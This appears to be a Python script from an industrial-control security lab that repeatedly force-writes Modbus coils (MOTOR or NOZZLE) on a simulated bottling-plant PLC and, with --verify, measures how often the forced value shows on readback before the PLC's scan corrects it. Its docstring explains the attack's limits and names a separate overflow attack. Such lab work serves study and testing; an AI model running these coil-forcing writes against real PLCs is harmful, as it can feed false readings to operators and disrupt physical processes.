#!/usr/bin/env python
"""Replaces the original attacks/move_and_fill.py and stop_and_fill.py.

Those scripts faked CONTACT/LEVEL to make the plant behave physically
incorrectly (fill while moving, overflow, etc). That's not possible
against this backend: LEVEL/CONTACT are genuine Discrete Inputs (no
Modbus write function code even targets them). Forcing MOTOR/NOZZLE
directly (what THIS script does) doesn't substitute for it either —
verified (ARCHITECTURE.md §9, 2026-09-11) that worldSim.advance() only
ever runs off the value softPlc.tick() just freshly computed, never off a
value force-written mid-scan. A bottle fills to completion on schedule no
matter how fast you flood MOTOR/NOZZLE here.

(A genuine overflow attack IS possible now, via a second, separate
mechanism — force_maintenance_overflow.py, ARCHITECTURE.md §6.4 — which
engages a maintenance-mode Coil first so the forced value survives the
scan cycle instead of reverting. This script is left as-is precisely
because it demonstrates why a *plain* forced write, without that,
doesn't work.)

What this script demonstrates instead — a real, narrower effect: forcing
a Coil DOES land in the register store immediately, so anything polling
that Coil directly over Modbus (not this simulator's own WebSocket
frontend, which never reads Modbus) can be fed a false reading for up to
one scan interval (~100ms) per write. Run with --verify to see this: the
script writes the forced value then immediately reads it back, and
reports (once per second, over that last second only) how often the PLC's
own next scan had already corrected it before the read landed.
"""

import argparse
import time

from common import MOTOR, NOZZLE, UNIT_ID, connect, run_until_interrupted

TAGS = {"motor": MOTOR, "nozzle": NOZZLE}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument("--tag", choices=TAGS.keys(), default="motor")
    parser.add_argument(
        "--value", choices=["on", "off"], default="on", help="forced value to hold"
    )
    parser.add_argument(
        "--verify",
        action="store_true",
        help="read the coil back after each write and report how often the forced value was still visible",
    )
    args = parser.parse_args()

    address = TAGS[args.tag]
    value = args.value == "on"

    client = connect(args.host, args.port)
    print(
        f"Flooding {args.tag.upper()}={value} on {args.host}:{args.port} "
        f"(Ctrl+C to stop)..."
    )

    total_writes = 0
    window_writes = 0
    window_forced = 0
    last_report = time.monotonic()

    def step():
        nonlocal total_writes, window_writes, window_forced, last_report

        client.write_coil(address, value, slave=UNIT_ID)
        total_writes += 1
        if not args.verify:
            return

        window_writes += 1
        rr = client.read_coils(address, count=1, slave=UNIT_ID)
        if not rr.isError() and rr.bits[0] == value:
            window_forced += 1

        now = time.monotonic()
        if now - last_report >= 1.0:
            pct = 100 * window_forced / window_writes if window_writes else 0
            print(
                f"  {total_writes} writes sent; forced value was visible on "
                f"readback {pct:.0f}% of the time in the last second (the rest: "
                f"the PLC's own scan had already corrected it back)"
            )
            last_report = now
            window_writes = 0
            window_forced = 0

    run_until_interrupted(client, step)


if __name__ == "__main__":
    main()
